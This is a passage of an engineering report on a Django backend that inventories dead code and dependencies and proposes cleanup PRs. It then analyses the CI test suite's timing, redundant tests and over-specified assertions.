    | U5 | `export_members` management command | `members/management/commands/export_members.py` | No reference outside the command itself, but it is a plausible ops tool (`import_members` is documented). Keep it or document it. |
    | U6 | Dependencies used only by docs or CI that are installed in **runtime** deps: `coverage`, `sphinx`, `sphinxawesome-theme` | `pyproject.toml` | They are used (Makefile and `docs/source/conf.py`), so they should move to `[dependency-groups]` dev/docs rather than be deleted. Check the Dockerfiles and the `build-docs.yml` install step first. |
    | U7 | `tomli` | `pyproject.toml`, `settings/__init__.py:15` | `requires-python >= 3.13` has stdlib `tomllib` with the same API. It is a compatibility shim. Check `deploy/config-template/pyproject.toml` before dropping it. |
    | U8 | Admin-only deps after the admin removal: `django-jet-reboot`, `django-nested-admin`, `django-markdownx` | `pyproject.toml`, `INSTALLED_APPS`, `urls.py` | `markdownx` is harder: `startpage/models.py:8,21,51` uses `MarkdownxField` and `startpage/migrations/0001_initial.py` imports `markdownx.models`. Switch to `TextField` (no DB change) and edit or squash the migration import before dropping the package. |
    | U9 | `RestrictedFileField.clean` reads `f._size` | `jdav_web/utils.py:56-60` | `_size` is a pre-Django-2 attribute. The `AttributeError` is swallowed and logged, so this branch never works. It is also a model-field `clean` that assumes an `UploadedFile`. The size check that actually runs is the `file_size_validator` validator. The `max_upload_size` branch is dead. |
    | U10 | Defensive `getattr(settings, "X", default)` where X is always defined (`FRONTEND_BASE_URL`, `FINANCE_RULESET`, `CONFIG_DIR_PATH`, `FINANCE_*_HOURS/MINUTES`) | `mailer/mailutils.py:136`, `equipment/services.py:1041`, `finance/engine/versions.py:89-92`, `finance/tasks.py:78,105` | Harmless. mypy-checked code may need them, because `settings` is `Any` there. Low value. |
    | U11 | Write-only audit fields: `ReservationApproval.decided_at` | `equipment/models.py:528` | Written in `services.py:493` and never read or exposed. Probably meant for auditing, so keep it unless a reader is planned. |
    | U12 | `BROKER_URL` (old-style Celery name) | `settings/components/base.py:166` | Live. Celery 5 still reads it via `config_from_object` without a namespace, but it is deprecated in favour of `CELERY_BROKER_URL` plus `namespace="CELERY"`. Not dead. |
    | U13 | `SEKTION_BOARD_MAIL` / `section.board_mail` | `settings/local.py:15` | Only used as the default of `crisis_intervention_mail`. Keep. |
    
    ## 5. Checked and found live (no action)
    
    - **Every TOML config key** in deploy/docker/agent configs has a `get_var`/`get_text` reader.
    - **Every Ninja router** is registered in `jdav_web/api.py:_register_routers`.
    - Statement proxy models (`StatementUnSubmitted/Submitted/Confirmed`, `StatementOnExcursionProxy`, `Bill*Proxy`) look admin-only, but their **permissions** (`process_statementsubmitted`, `may_manage_confirmed_statements`, `add_obj_statementonexcursionproxy`, `change_global_billonstatementproxy`, …) are checked by `finance/api/router.py`, `finance/api/schemas.py`, the heidelberg ruleset and `members/models/member.py:457-481`. Keep them, or migrate the permissions before removing any.
    - The `Statement` money properties (`total_bills_not_covered`, `total_transportation`, `total_nights`, `subsidies_paid`, …) are read by name through `StatementOverview` in `finance/api/schemas.py:204-228`.
    - `Feedback.has_context` (schema field), `Part.last_inspection` (`equipment/api/serialize.py:411`), `Excursion.head_count` (schema), `Group.sorted_members` and `Member.ticket_tag` (`group_checklist.tex`), `birth_date_str` (`seminar_report.tex`), `address_multiline`/`contact_phone_number` (`crisis_intervention_list.tex`), `grouped_bills` (`seminar_report.tex`).
    - `logindata.rights.requirement_change_refusal` / `group_deletion_refusal` and `two_factor.set_*_requirement` / `remove_all` are used by `logindata/api/admin_router.py`, which is the API, not the Django admin.
    - Framework hooks: `finance/engine/loader.py` (`find_spec`/`create_module`/`exec_module`), `mailer/lmtp.py` (`handle_RCPT`/`handle_DATA`), `logindata/oidc.py`, `logindata/oauth.py`, middleware, checks, `AppConfig.ready` imports, `finance/signals.py` (connected by hand).
    - Management commands invoked from entrypoints, docs or CI: `run_lmtp`, `ensuresuperuser`, `ensure_frontend_oauth_app`, `populate_test_data`, `importruleset`, `checkruleset`, `verifyrulesets` (via `importruleset`), `dumpruleset` (referenced in `finance/store.py`), `check_address_collisions`, `import_members`.
    - Dependencies `bcrypt` (`BCryptPasswordHasher`), `redis` (broker), `pymemcache` (cache backend), `mysqlclient`/`psycopg` (DB engines), `uwsgi`, `segno`, `pyotp`, `webauthn`, `openpyxl`, `xlsxwriter`, `schwifty`, `pypdf`, `aiosmtpd`, `django-markdownify` (startpage templates), `django-celery-email`, `django-celery-beat`, `django-cors-headers`, `django-split-settings`, `mozilla-django-oidc`, `django-oauth-toolkit`, `rules`.
    - Squashed migrations: the replaced originals are already deleted. Migrations import `utils`, `members.models.gen_key`, `rules.contrib.models` and `markdownx.models`, so those modules and symbols have to stay importable.
    
    ## 6. Size estimate
    
    | Bucket | Lines (approx.) |
    |---|---|
    | CERTAIN (section 1, excluding the static binary) | ~480 code/templates (+132 CSS, 48 KB PNG, 1 dep), plus 2 small schema migrations (Receipt, waiting-list fields) |
    | LIKELY, test-only (section 2, excluding T10) | ~140 production lines + ~100-150 test lines + 128 KB PDF |
    | LIKELY, admin-only, outside `admin.py` (section 3, excluding A13-A16) | ~350-400 |
    | Legacy `material` app (A13) | ~470 + migration |
    | UNSURE legacy server-rendered flows and startpage (U1-U3), if retired | ~2,500-3,000 including templates, plus ~650 KB static |
    
    ---
    
    ## 7. Proposed cleanup PRs (independent, small first)
    
    **PR 1: Remove dead mail tooling and unused settings** (risk: very low)
    - Delete `notify_active` (broken), `reply_addrs`, `get_assoc_addr`, `get_forward_addrs`.
    - Remove `CONGRATULATE_MEMBERS_MAX`, `NOTIFY_MOST_ACTIVE_TEXT`, `MAIL_FOOTER`, `DIGITAL_MAIL` (and the `digital_mail` lines in the two sample TOMLs), and `USE_L10N`.
    - Drop the commented-out `easy_select2` and `subscribe` lines.
    - Check: `manage.py check`. If anyone's `settings.toml` sets `digital_mail` or `congratulate_members_max`, it is silently ignored, which is harmless.
    - About 250 lines.
    
    **PR 2: Remove orphan templates, static files and the dead tag** (risk: very low)
    - Delete C11 to C16: the 4 mailer templates, 2 `*_wrong_password` templates, `registration_form_empty.tex`, `jugendleiterinnen.html`, `static/general/base.css`, `static/admin/img/logo_sidebar.png`, and the `datetime_short` filter with its test.
    - Section deployments can override templates via `CONFIG_DIR_PATH/templates`. None of these names are looked up, so an override would be dead too.
    - About 280 lines.
    
    **PR 3: Remove test-only model and helper code** (risk: low)
    - Remove T1 to T9 and their tests: `v32_fields` + the V32 PDF, `serve_pdf`, `merge_pdfs`, `qualities_tex`/`skills`, `waiting_confirmation_needed`, `may_register`, `may_list`, `is_own_training`, `real_per_yl`, `org_fee_payant`, `is_blocking`, `is_open`, `StatementManager`, and `RestrictedFileField`'s dead `_size` branch (U9).
    - Before merging, confirm with maintainers that the V32 form isn't planned for the SPA.
    - About 140 production lines and about 150 test lines.
    
    **PR 4: Drop dead schema** (risk: low-medium, because of migrations)
    - `finance.Receipt` (`DeleteModel`) and `MemberWaitingList.registration_key`/`registration_expire` (`RemoveField`).
    - Run `makemigrations --check` afterwards. Coordinate the migration numbering with the admin-removal branch.
    
    **PR 5: Dependency hygiene** (risk: low)
    - Remove `auditlog3`.
    - Move `coverage`, `sphinx` and `sphinxawesome-theme` into `[dependency-groups]` (dev/docs) and adjust `Makefile`, the CI workflows and `docker/development` to install those groups.
    - Replace `tomli` with stdlib `tomllib`.
    - Regenerate `uv.lock`.
    
    **PR 6: Follow-up to the admin removal** (risk: medium; depends on the admin PR landing)
    - Remove A1 to A11 and A14: the admin index monkeypatch in `jdav_web/views.py`, `admin_login`, the admin and jet URL routes, `overview_extras`, `startpage_tags`, `get_documentation_url`, Klettertreff wrappers, `list_display` helpers and `short_description`/`admin_order_field`/`boolean` attributes, `led_groups`/`led_freizeiten`, admin forms in `mailer/models.py` and `logindata/forms.py`, `get_dropdown_display`/`add_members`, `finance.inputs.form_field`, `source_display`/`destination_display`, `utils.get_member`, `jet.py`, `SIDEBAR_DISABLED_APPS`, `qrcode.js`, `nested_admin`, `jet` and `markdownx` (after switching `MarkdownxField` to `TextField` and fixing the migration import).
    - **Prerequisites** (A15, A16): add API or UI for un-suspending bounced addresses, and create the members Celery beat `PeriodicTask`s in code, as `equipment/migrations/0002_schedule_notices.py` does. Until then those features have no UI.
    - About 400 lines plus 3 dependencies.
    
    **PR 7: Retire the legacy `material` app** (risk: medium; needs a data decision)
    - Export or migrate any `material` rows into `equipment`, or confirm they can be dropped.
    - Then remove it from `INSTALLED_APPS` and delete the app plus its tables (`migrate material zero`, or a `DeleteModel` migration before the app is removed).
    - Clean the `material.*` permission tuples out of future permission-group code; old migrations can keep them.
    - About 470 lines.
    
    **PR 8 (later, product decision): Retire the legacy server-rendered public flows** (risk: medium-high)
    - Make `FRONTEND_BASE_URL` mandatory (system check).
    - After a grace period for links already mailed (or after adding redirects from the old Django paths to the SPA routes in nginx or a tiny view), delete U1 to U3: `members/views.py`, `mailer/views.py`, `logindata/views.py`, the legacy startpage and Ludwigsburg Alpin views, their URLs, about 60 templates and their static files, and the `flow_link` fallback.
    - About 2,500-3,000 lines.
    - Optionally decide the SPA-uncalled API operations (U4) at the same time.
    
[330] Cleanup analysis: tests (main 21445fbe, 2026-12-06)
    # kompass backend test suite: speed, redundancy, over-specification, infrastructure
    
    Source: main @ 21445fbe (`/tmp/cleanup/src/chrisflav-kompass-21445fb/jdav_web`, all paths below are relative to that). CI log: `/tmp/cleanup/ci.log`.
    Scope: Django tests only. Frontend tests are excluded. Admin tests are counted but not reviewed.
    Helper scripts and the full per-class timing table: `/tmp/cleanup/scripts/` (`class_durations.txt` lists all 289 classes).
    
    ---
    
    ## 0. How the timings were obtained, and how far to trust them
    
    - **How CI runs the suite.** It runs `coverage run manage.py test <12 app labels> --parallel auto` (docker/test/entrypoint-master.sh). The log shows **4 workers**: "Cloning test database" appears 4×, and the databases `test_kompass_1..4` are destroyed at the end.
    - **No per-test durations exist.** Django's parallel runner sends results back **one TestCase class (subsuite) at a time**. Every test of a class is printed in one burst with near-identical timestamps (e.g. ci.log:2353-2358). Only the **completion time of each class** can be read from the log.
    - **How per-class durations were reconstructed:**
      - I re-derived the dispatch order statically. Django's discovery runs in label order; unittest sorts modules by `os.listdir` and classes alphabetically via `dir()`. Django's `reorder_tests` then puts `TestCase` first and `SimpleTestCase`/`TransactionTestCase` after, in discovery order.
      - The pool runs `imap_unordered` with chunksize 1, so the k-th dispatched class starts at the (k-4)-th completion.
      - Result: 289 classes, all of them matched to the log, **0 negative durations**. The total is 303 worker-seconds, which matches 4 × 81 s of wall time. That is a strong consistency check.
      - Values are still estimates, ±0.1 s per class. Each class includes its share of setUp.
    
    ### Where the CI "make test-only" step spends its time (2 min 21 s)
    
    | Phase | Time | Evidence |
    |---|---|---|
    | Container start and MySQL wait, compilemessages | ~13 s | ci.log 09:29:11.8 → 09:29:31 |
    | Creating the test DB by **running all migrations** | ~17 s | `Applying …` 09:29:31.4 → 09:29:48.3 |
    | Cloning 4 worker DBs with mysqldump | ~1.3 s | 09:29:48.3 → 09:29:49.6 |
    | **Tests** (`Ran 2336 tests in 81.436s`) | 81.4 s | ci.log:5131 |
    | `coverage combine`, `html --show-contexts`, `json`, `report` ×2 | ~19 s | 09:31:12.6 → 09:31:31.6 |
    
    ### The critical path
    
    - **All `TestCase` classes finish at about t = 54 s.** The last 27 s of wall time (54 → 81 s) run nothing but the **7 migration `TransactionTestCase`s**, plus a handful of trivial `SimpleTestCase`s queued behind them.
    - They are dispatched last because Django orders `TransactionTestCase` after `TestCase`. Reconstructed tail:
      - `AnswersFromColumns`: 53.7 → 74.6 s
      - `RulesetStore`: 54.3 → 81.4 s
      - `StatementSettingsSnapshot`: 54.7 → 65.1 s
      - `Status`: 55.4 → 78.6 s
    - **The migration tests are therefore the single largest wall-clock lever**: about 86 worker-seconds, and roughly 27 s of wall time on the tail.
    
    Not part of the test step, but visible in the same job:
    - The docker build re-ran `pip install -r requirements.txt` (68 s, ci.log "#19 DONE 67.9s"), although the layer was reported CACHED first.
    - An image export/push took 49 s ("#22 DONE 49.2s").
    
    These belong to the CI review, not the test review.
    
    ---
    
    ## 1. Slow tests
    
    ### Top 30 classes by estimated duration (worker-seconds, whole class)
    
    | # | s | tests | class | Why |
    |---|---|---|---|---|
    | 1 | 27.1 | 4 | finance.tests.migrations.RulesetStoreMigrationTestCase | TransactionTestCase. Each test migrates finance back to 0015, which unapplies everything that depends on it across apps, then forward to 0016. `MigrationTestCase.tearDown` migrates the whole project to the leaf nodes again (finance/tests/migrations.py:19-22, 153-194). After that comes a full-table flush. About 6.8 s per test. |
    | 2 | 25.0 | 7 | finance.tests.parity.ParityTestCase | Every test rebuilds **15 scenarios** (finance/tests/parity.py, `Scenario(` ×15). Each builds an excursion, members, bills and an LJP proposal (parity.py:490-560), under 1-2 settings sets. A statement is **re-evaluated by the rule engine on every save** of itself or a bill (see the comment at finance/tests/models.py:73-77). All of this happens in-test (`_run`, parity.py:697-704); there is no setUpTestData. |
    | 3 | 23.2 | 1 | finance.tests.migrations.StatusMigrationTestCase | Migrates back to `finance.0009` (migrations.py:29-35). That unapplies finance 0010-0025 and every members, equipment and feedback migration that depends on them, then goes forward again, then tearDown re-migrates to leaf. |
    | 4 | 20.9 | 6 | finance.tests.migrations.AnswersFromColumnsMigrationTestCase | Back to 0020 and forward to 0022 for **each of the 6 tests**, with cleanup re-migration (migrations.py:275-322, 365-391). |
    | 5 | 14.3 | 24 | members.tests.basic.FreizeitAdminTestCase | **Admin.** PDF admin actions (`PDFActionMixin`, basic.py:2003) call real pdflatex. |
    | 6 | 12.0 | 6 | contrib.tests.ExportOpenapiTest | One test spawns a **subprocess** that runs `export_openapi.py`: a full django.setup plus schema build (contrib/tests.py:330). The ~700 KB schema is rebuilt 5 more times in-process because `get_openapi_schema()` is uncached (contrib/openapi.py:33; tests at :289, :308/:310, :379, :414). |
    | 7 | 10.4 | 1 | finance.tests.migrations.StatementSettingsSnapshotMigrationTestCase | Back to 0012 and forward to 0013 (migrations.py:96-123), then tearDown. |
    | 8 | 9.8 | 38 | finance.tests.models.StatementTestCase | Already uses setUpTestData (models.py:72). What remains is rule-engine evaluation on each save inside the tests. |
    | 9 | 9.8 | 38 | members.tests.basic.MemberAdminTestCase | **Admin.** |
    | 10 | 9.5 | 19 | members.tests.basic.PDFTestCase | Real pdflatex for almost every test, ~0.5 s each (render_tex / fill_pdf_form, basic.py:516-528). setUp creates 15 members × 2 list entries per test (basic.py:491-514). This is legitimate template-compiles smoke coverage. |
    | 11 | 9.0 | 81 | finance.api.tests.FinanceApiTestCase | Per-test setUp (api/tests.py:65), per-request AccessToken creation, statement evaluation on save. |
    | 12 | 7.7 | 27 | finance.tests.api_forms.FinanceFormApiTestCase | setUp creates an Application, 7 users+members, 3 permission grants, an excursion, 4 list entries and an evaluated statement **per test** (api_forms.py:45-76). |
    | 13 | 6.4 | 33 | members.tests.api_documents.MembersDocumentsApiTestCase | Many 200-path tests render real PDFs (`Content-Type application/pdf`, e.g. :176, :200, :220, :240, :283, :414, :443, :454). |
    | 14 | 6.3 | 7 | finance.tests.api_queries.StatementListQueryCountTestCase | Creates n statements with participants in loops (api_queries.py:33, 77, 104, 149-198). Each statement save evaluates rules. |
    | 15 | 4.7 | 23 | members.tests.basic.FreizeitTestCase | BasicMemberTestCase setUp plus excursion builders (`add_memberonlist_by_*`, utils.py:149-222). |
    | 16 | 4.7 | 35 | equipment.api.tests.MaterialApiTestCase | `ApiMixin.setUp` (equipment/api/tests.py:71-95) runs `setUpMaterial` (~15 inserts), 6 users, permission lookups and an Application; a new token for every request (:97-105). |
    | 17 | 3.9 | 19 | finance.tests.admin.StatementSubmittedAdminTestCase | **Admin.** |
    | 18 | 3.5 | 25 | finance.tests.approval.SectionWithTwoSignaturesTestCase | Per-test setUp with statements evaluated on save. |
    | 19 | 3.4 | 9 | finance.tests.api_member_refs.FinanceMemberRefTestCase | Same as #18. |
    | 20 | 3.1 | 54 | mailer.api.tests.MailerApiTestCase | setUp :72-102: 3 users, 3 members, about 10 `Permission.objects.get`. Token per request. |
    | 21 | 2.4 | 34 | startpage.api.tests.StartpageApiTestCase | setUp :59-98 grants 24 permissions one by one, about 50 queries per test. |
    | 22 | 2.3 | 43 | members.tests.account_takeover.AccountTakeoverApiTestCase | Per-test setUp. |
    | 23 | 2.3 | 1 | equipment.tests_migrations.ScheduleNoticesMigrationTestCase | TransactionTestCase: back to equipment 0001, forward, tearDown, flush (:12-29). |
    | 24 | 2.2 | 34 | members.tests.basic.MemberTestCase | BasicMemberTestCase.setUp (utils.py:82-146, about 30 queries) per test. |
    | 25 | 2.2 | 13 | members.tests.basic.MemberUnconfirmedAdminTestCase | **Admin.** |
    | 26 | 2.0 | 44 | members.tests.api.MembersApiTestCase | Per-test setUp plus a token per request. |
    | 27 | 2.0 | 51 | members.tests.api_crud.MembersCrudApiTestCase | Same as #26. |
    | 28 | 1.9 | 18 | finance.tests.approval.HeidelbergApprovalTestCase | Per-test setUp. |
    | 29 | 1.9 | 9 | members.tests.basic.GroupAdminTestCase | **Admin.** |
    | 30 | 1.9 | 11 | members.tests.basic.MemberWaitingListAdminTestCase | **Admin.** |
    
    By module (worker-seconds):
    
    | Module | s |
    |---|---|
    | members.tests.basic | 54.9 |
    | finance.tests.migrations | 47.7 (86.4 s counting all migration tests) |
    | finance.tests.parity | 25.0 |
    | contrib.tests | 12.1 |
    | finance.tests.models | 10.2 |
    | finance.api.tests | 9.0 |
    | equipment.api.tests | 8.9 |
    | finance.tests.api_forms | 7.7 |
    | finance.tests.admin | 6.9 |
    | finance.tests.approval | 6.5 |
    | members.tests.api_documents | 6.4 |
    | finance.tests.api_queries | 6.2 |
    
    ### Checklist of the usual causes
    
    - **Fast password hasher: yes.** MD5 is configured when `sys.argv[1:2] == ["test"]` (jdav_web/settings/components/base.py:179-184). This works under `coverage run manage.py test`. It is fragile: it silently stops working under pytest-django, or with any runner whose argv differs. A dedicated test settings module, or setting it in a custom `TEST_RUNNER.setup_test_environment`, would be robust.
    - **setUpTestData: used once in the whole suite** (finance/tests/models.py:72), against **200 `def setUp(`**. This is the main per-test overhead, because every API class rebuilds users, permissions, an Application and members per test, and mints a new AccessToken on every request.
    - **pdflatex: real in CI.**
      - Only 2 places mock `members.pdf.render_tex` (basic.py:1576, :2178, both admin). equipment mocks its own router's `render_tex` (equipment/api/tests.py:667, 813, 1035, 1045).
      - PDF-heavy classes: PDFTestCase (9.5 s), FreizeitAdmin (14.3 s, admin), api_documents (6.4 s), plus finance documents (0.9 s).
    - **Celery: not involved.** There are no `.delay`/`apply_async` calls in app code and no eager setting needed.
    - **Real sleeps: none.** No `time.sleep` in tests.
    - **Network:** no real sockets or ports. LMTP handlers are called directly and SMTP is mocked (mailer/tests/delivery.py:103). The only "external" process is the openapi subprocess (contrib/tests.py:330).
    - **Migrations:**
      - Building the test DB runs all 164 migrations (17 s). `--keepdb` is not used in CI.
      - The 7 migration TransactionTestCases are 86 worker-seconds and on the critical path. Each also triggers a full flush of ~100 tables after every test.
    - **Rule engine on save.** Every `Statement`/`Bill` save re-evaluates the section ruleset (comment at finance/tests/models.py:73-77: "made this setup about two seconds, 49 times over"). This is the hidden multiplier behind finance classes #2, 8, 11, 12, 14, 18, 19, 28. It is worth profiling `finance/engine/statements.py` once. If loading the ruleset is part of each evaluation, caching the compiled ruleset per version would speed up the app as well as the tests.
    - **Coverage overhead:**
      - `dynamic_context = test_function` (jdav_web/.coveragerc) makes coverage record a context switch per test.
      - `coverage html --show-contexts` is the slowest part of the ~19 s post-processing.
      - `coverage report` runs twice (entrypoint-master.sh: `coverage report --show-missing` and again `> coverage_report.txt`).
    
    ### Levers, in order of wall-clock impact (current: tests 81 s, step 141 s)
    
    1. **Migration tests (~27 s wall, ~86 worker-s).** Options, from least to most invasive:
       - (a) Rewrite the simple ones as plain `TestCase`s that import the migration module and call its RunPython function with `django.apps.apps`. This works where the function only touches models and columns that still exist: equipment 0002 (`create_schedule`/`remove_schedule`), mailer 0011 (`backfill_created_at`), possibly finance 0024. It keeps the migration lines covered and saves ~3-5 s of worker time.
       - (b) For migrations already shipped in a release (finance 0010, 0013, 0016, 0021/0022), delete the TransactionTestCase and mark the RunPython bodies `# pragma: no cover` with a comment like "tested at release X". Squashing finance migrations later removes the question for good.
         - Coverage: these files are in the 100% gate. The forward functions run during test-DB creation, but on empty tables, so only loop headers are covered. Without the tests, the loop bodies and reverse functions become uncovered, so a pragma (or an `omit` of those files) is required.
       - (c) If they must stay, move them into a separate CI job or `@tag("migrations")`, so they don't extend the main job's tail. Merely dispatching them first (e.g. a custom `reorder_by`) saves only ~5 s, because their 86 s of total work remains.
       - Expected result of (a)+(b): tests 81 s → ~55 s.
    2. **Admin removal (in progress elsewhere): ~260 tests, ~47 worker-s, about 12 s wall.** See section 1.1.
    3. **setUpTestData for API/fixture base classes.**
       - One shared `contrib/testing.py` ApiTestMixin, with users, grants and the Application in `setUpTestData` and one token per user.
       - Plus `BasicMemberTestCase` (members/tests/utils.py:82), `BasicMailerTestCase` (mailer/tests/utils.py:9), equipment `ApiMixin`/`MaterialFixture`, startpage `BasicTestCase`, and FinanceApi, FinanceForm and approval setUps.
       - Estimate: 20-30 worker-s, about 5-8 s wall.
    4. **ParityTestCase: 25 → ~5 worker-s.** Build the 15 scenarios once per settings set in `setUpTestData` (statements are only read afterwards), or delete the class once the legacy properties are gone. Its docstring says it pins a port against reproduced legacy arithmetic, which is a transitional purpose. About 5 s wall.
    5. **ExportOpenapiTest: 12 → ~2 worker-s.**
       - Replace the subprocess test with a CI step: `python export_openapi.py && git diff --exit-code`.
       - Build the schema once in `setUpClass`.
    6. **PDF:**
       - Keep one real-render smoke test per template (PDFTestCase already is that).
       - In permission/status-code tests (api_documents 403/422 paths, finance documents), patch `members.pdf.render_tex`/`subprocess.run`.
       - Estimate: ~4-6 worker-s.
    7. **Outside the test runner (step time, not test time):**
       - Drop `--show-contexts` and/or the html report in CI, or upload the raw `.coverage` instead. Run `coverage report` once and `tee` it. Estimate ~8-12 s.
       - Consider whether `dynamic_context` is needed in CI at all (estimated 5-15 % of test time).
       - Test-DB creation (17 s) could be cut by squashing old migrations.
    
    **Realistic target: tests 81 s → ~40-45 s; "make test-only" step 141 s → ~90 s.**
    
    ### 1.1 Admin-only tests (counted, not reviewed)
    
    About **260 tests in total** (~11 % of 2336), about **47 worker-s** (~15 % of suite time).
    
    - **Classes named `*Admin*` (234 tests, 44.7 s):**
      - members.basic:
        - FreizeitAdmin 24
        - MemberAdmin 38
        - MemberUnconfirmedAdmin 13
        - GroupAdmin 9
        - MemberWaitingListAdmin 11
        - MemberNoteListAdmin 6
        - KlettertreffAdmin 3
        - MemberTrainingAdmin 2
        - InvitationToGroupAdmin 1
        - MemberAdminForm 1
      - members.account_takeover.AccountTakeoverAdmin 16
      - finance.admin:
        - StatementSubmitted 19
        - StatementUnSubmitted 15
        - StatementConfirmed 8
        - TransactionAdmin 5
      - finance.commands.RulesetAdminTestCase 10
      - logindata.admin.RightsAdmin 20
      - logindata.two_factor_policy:
        - ClassicAdmin 4
        - AdminReset 1
      - logindata.two_factor.AdminLogin 3
      - mailer.admin: 15+1+2+1
      - contrib.CommonAdminMixin 5
      - ludwigsburgalpin.TerminAdmin 2
    - **AdminTestCase-based without "Admin" in the name (16 tests):**
      - members.basic: PermissionTestCase 3, FilteredMemberFieldMixinTestCase 4, AgeFilter 2, InvitedToGroupFilter 3, ConfirmedInvitationToGroupFilter 2, ParticipantFilter 2 (basic.py:902, 3993, 4314-4400)
      - MemberOnListInlineFormTestCase 1
    - **Admin pieces inside other classes:**
      - material: NotTooOldFilter 3 + admin_thumbnail 2 (material/tests.py:89-102, 186-248)
      - jdav_web/tests.py:142, 151, 160 (custom_app_index, which patches the private `_original_app_index`)
      - logindata two_factor_policy.py:914
      - ludwigsburgalpin/tests.py:44
    - **Coverage traps when the admin goes:**
      - `material/models.py:67-82` (`ownership_overview`, `not_too_old`) is used only by MaterialAdmin. Its non-admin tests (material/tests.py:104, :111) will then be testing dead code, so delete both together.
      - `logindata/forms.AdminLoginDatumCreationForm` is used only by logindata/admin.py:16.
      - `members/tests/api_field_view.py` tests the API against `FreizeitAdmin.field_view_permissions` (imports members.admin at :13-18). That test, and the permission source, must move.
      - `mailer/migrations/0011` depends on `("admin", …)` and uses `LogEntry` (:17, :41). Its test (mailer/tests/migrations.py:15) and the migration itself break if `django.contrib.admin` leaves INSTALLED_APPS.
      - logindata two_factor_policy.py:951 and :970 use the admin index `/de/kompass/` as a generic target. Retarget them; don't delete.
      - Use the existing coverage contexts (`coverage html --show-contexts`) to find lines covered *only* by admin tests, e.g. PDF generators reached through FreizeitAdmin actions, before deleting.
    
    ---
    
    ## 2. Useless or redundant tests
    
    The structural root cause: tests are filed **by the PR that added them**, not by subject. Examples:
    - members: `api.py`, `api_parity.py` ("admin-parity expansion"), `api_gaps.py` ("parity-gap endpoints"), `api_crud.py`, `api_queries.py`
    - finance: `api/tests.py` and `api/tests_parity.py`, plus `tests/api_*.py`
    - startpage: `api/tests.py`, `tests_public.py`, `tests_parity.py`
    - ludwigsburgalpin: `api/tests.py`, `tests_public.py`, `tests_parity.py`
    
    Each file re-implements setUp, `auth()` and the 401/403 checks. Few tests are literal duplicates, but the boilerplate is.
    
    ### Literal or near duplicates (safe to delete; coverage is kept by the named test)
    
    | Remove | Duplicate of | Notes |
    |---|---|---|
    | startpage/api/tests_parity.py:77 | startpage/api/tests.py:121 | Sections, plain user, 403. Fold the rest of tests_parity.py (6 tests, own setUp :36) into tests.py. |
    | startpage/api/tests.py `*_crud` (:241, :258, :336, :369) | :394-590 | Create+read is already done by the dedicated create/update/delete tests (~8 tests). |
    | startpage/api/tests_public.py `*_matches_schema` ×6 (:121, :166, :185, :240, :280, :376) | Content tests :106, :156, :177, :226, :273, :353 | **Cannot fail**: the endpoints declare `response=Schema` (startpage router.py:372, :398, :408), so django-ninja emits every field. The `_assert_matches` helper (:35) is still used at :261, :271, :337, :345. |
    | ludwigsburgalpin api/tests_public.py:180 | api/tests.py:144 | Same create payload. |
    | ludwigsburgalpin api/tests_parity.py:129 | tests_parity.py:92 | Same request, same 200. |
    | ludwigsburgalpin api/tests_parity.py:137 | tests_public.py:198 | Invalid choice on update → 422. |
    | ludwigsburgalpin tests_public.py:88-112 (literal key set) | tests_parity.py:92-115, and implied by tests_public.py:114-136 | |
    | `test_requires_authentication` ×10, `test_invalid_token_rejected` ×8 (log names) | One parametrised test over all routers | All go through the same `contrib/api/auth.py` path. Keep one per router *prefix* if router-level auth wiring is the concern; otherwise keep one in total. contrib/tests_api_edges.py:57 and :62 also duplicate logindata/tests/api_tokens.py:167. |
    | contrib/tests_api_edges.py:47 (token resolves), :81 (`get_member`), :101 (ping) | Every authenticated API test; :141 | |
    | mailer lmtp.py:121, delivery.py:32, lmtp.py:279 | Each other | All three assert the same two `send_raw` calls. Keep delivery.py:32 (unit) and one lmtp end-to-end. |
    
    ### Tests asserting nothing, or only coverage
    
    | Test | Problem | Action |
    |---|---|---|
    | members/tests/basic.py:465 `test_demote_to_waiter` | Calls `demote_to_waiter()`, asserts nothing. | Assert the resulting waiter row and that the member is gone. Don't delete: that would leave a coverage gap in `demote_to_waiter`. |
    | members/tests/basic.py:3433 `test_notify_left_waitinglist` | Calls and asserts nothing. | Assert `mail.outbox`. Same coverage caveat. |
    | contrib/tests.py:56-62, :75-79 | `issubclass`/metaclass/`callable` checks: Python behaviour. | Delete. The lines are covered by any use of the classes. |
    | contrib/tests.py:114-139 | Comment says "trigger missing line 147"; asserts `is not None`. | Admin; goes away. |
    | material/tests.py:28, :71 | `hasattr(meta, "verbose_name")` is always true. | Delete; nothing is lost. |
    | `test_str` ×20 (log) | `__str__` coverage tests. | Cheap; keep. Optionally fold into one `subTest` table per app. |
    | startpage/tests.py:294 | `len(urlpatterns) == 2` | Assert the behaviour (route resolves or 404s) instead. |
    
    ### The same behaviour tested at 3+ layers (keep, but stop adding)
    
    - **2FA lockout** is tested 4×: logindata/tests/two_factor.py:130, :406; api_two_factor.py:550; two_factor_policy.py:271. The unreadable-secret case 3× (:95, :422, api :541). Each entry point has its own branch, so these are not removable today. They become removable when the classic HTML login is retired in favour of the API.
    - **Bounce handling:** mailer lmtp.py:81, :169 and bounce.py HandleTestCase.
    - **Registration, unsubscribe and waiting-list flows** have two live implementations, Django views and the public API (members basic.py:2995-3720 vs members/tests/api_public.py; mailer views.py vs api_public.py; logindata views.py Register vs api_public). Both sets are needed while both implementations exist. Once the SPA replaces the template views, delete the view tests together with the views.
    - **finance:** `ParityTestCase` (tests/parity.py) pins the engine against a re-implementation of the deleted legacy properties (`class legacy`, parity.py:107-270, about 160 lines of test code that exists only to be compared against). Retire it once the port is accepted. The engine's own tests (`finance/tests/engine.py`, `rules.py`, `approval.py`, `models.StatementTestCase`) carry the semantics. Removal needs a coverage check: `legacy` is test code and disappears with the file.
    
    ---
    
    ## 3. Over-specific tests
    
    Overall the finance and members suites are fairly behavioural: few mocks of internals, and no `call_count` in finance or members except members/tests/tasks.py (4). The issues concentrate in the smaller apps.
    
    - **Query counts: good practice already.** All 8 query-count tests compare "few rows vs many rows" (`assertConstantQueries`, members/tests/api_queries.py:75; equipment/api :1052; mailer/api :293-398; startpage/api :212; feedback :144). There are no hard-coded counts. Only 2 `assertNumQueries` exist. Keep.
    - **Literal e-mail bodies and texts:**
      - equipment/tests.py has 18 literal mail-body assertions, some whitespace-exact (:729-745, :751-752).
      - feedback/api/tests.py:321-323.
      - logindata two_factor_policy.py:839 (a German literal).
      - 7 `site_text(...)` checks in equipment/api/tests.py (e.g. :991-1000).
      - members basic.py has 78 `assertContains`, 42 of them on translated UI strings (`_("…")`). Most are in admin classes, which will disappear.
      - Prefer asserting the variable parts (names, dates, links) over full rendered text.
